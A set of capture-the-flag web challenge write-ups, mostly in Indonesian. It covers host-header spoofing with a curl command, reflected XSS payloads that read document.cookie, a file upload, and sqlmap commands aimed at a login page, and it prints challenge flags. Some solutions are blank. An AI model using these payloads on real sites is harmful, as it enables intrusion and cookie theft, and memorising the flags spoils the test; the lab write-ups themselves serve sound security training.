# Trusted Callback
## desc
Sebuah endpoint internal digunakan untuk membangun callback URL berdasarkan informasi request yang diterima server.

Developer menganggap nilai tersebut aman karena berasal dari “lingkungan server”.

Telusuri bagaimana server menentukan tujuan callback, dan temukan cara agar sistem mengungkapkan informasi sensitif.

## solution
output normal ketika mengakses adalah
```bash
{
    "status": "ok",
    "server_host": "lab.bakactf.my.id",
    "trusted_host": "lab.bakactf.my.id",
    "callback_url": "https://lab.bakactf.my.id/"
}
```

dari sini kita tau bahwa dia akan mentrusted host yang hanya berasal dari host itu sendiri

jadi kita bisa tambahkan header host pada request kita

```bash
X-Forwarded-Host: 127.0.0.1
```

![1769234579811](images/web/1769234579811.png)

atau gunakan curl
```bash
curl https://lab.bakactf.my.id/trusted-area/trusted1.php -H "X-Forwarded-Host: 127.0.0.1"
```

## flag
BakaCTF{host_header_forwarding}

---

# Portal isekai – Trusted Gateway
## desc
Sebuah gerbang misterius hanya terbuka untuk pengunjung dari dunia tertentu. Sistem menentukan akses berdasarkan informasi yang diterima dari permintaan masuk. Temukan cara melewati pembatasan tersebut dan ungkap apa yang tersembunyi di balik portal.

## hint
hanya orang yang berasal dari dunia lain yang boleh memasuki gerbang ini

## solution


## flag

---

# Echoes from Another World
## desc
Sebuah portal antar dunia menampilkan pesan yang dikirim oleh pengunjung.

Sistem tampak sederhana, namun ada sesuatu yang menarik tentang bagaimana data diproses dan ditampilkan.

Amati dengan teliti apa yang terjadi ketika pesan dikirim dan bagaimana lingkungan browser berinteraksi dengan halaman ini.

## solution
sepertinya ini web yang rentan XSS

kita bisa gunakan payload ```?msg=<script>alert(1)</script>```

dan coba bbrp payload sampai dpt flag
```bash
<img src=x onerror=alert(document.domain)>
<img src=x onerror=alert(document.cookie)>
```

```bash
__test=f022bf41b5d7d2bbb75b4cc322b60232; FLAG=BakaCTF%7Breflected_xss_cookie_leak%7D
```

## flag
BakaCTF{reflected_xss_cookie_leak}

---

# Not Everything Uploaded
## desc
An upload gateway protects its system by checking file types.

Only images are allowed.

## solution
cukup upload file di web ini dengan file format png dan akan berhasil mengupload file

## flag
BakaCTF{file_extension_bypass_success}

---

# SQL Injection Challenge
## desc
Website ini mengadakan sayembara SQL Injection.Terlihat banyak manusia dari berbagai negara telah mencoba challenge tersebut.

Namun siapa sangka,web tersebut memiliki flag dari BakaCTF.

Tugasmu adalah menemukan flag pada website tersebut.

Beberapa penguji sangat kesusahan untuk menembus security web challenge tersebut karena waf custom yang dibuat atmin.

## hint
WAF webnya sangat ketat.Besar kecil huruf sangat berpengaruh.Orang yang hanya mengandalkan tools online tidak akan pernah berhasil menembus waf yang saya buat.kecuali sepuh

## solution
```bash
sqlmap -u https://sqli.hackwebguadong.my.id/login.php --data="username=test&password=test"

sqlmap -u https://sqli.hackwebguadong.my.id/login.php \
--data="username=test&password=test" \
--batch --level=3 --risk=2
```

## flag
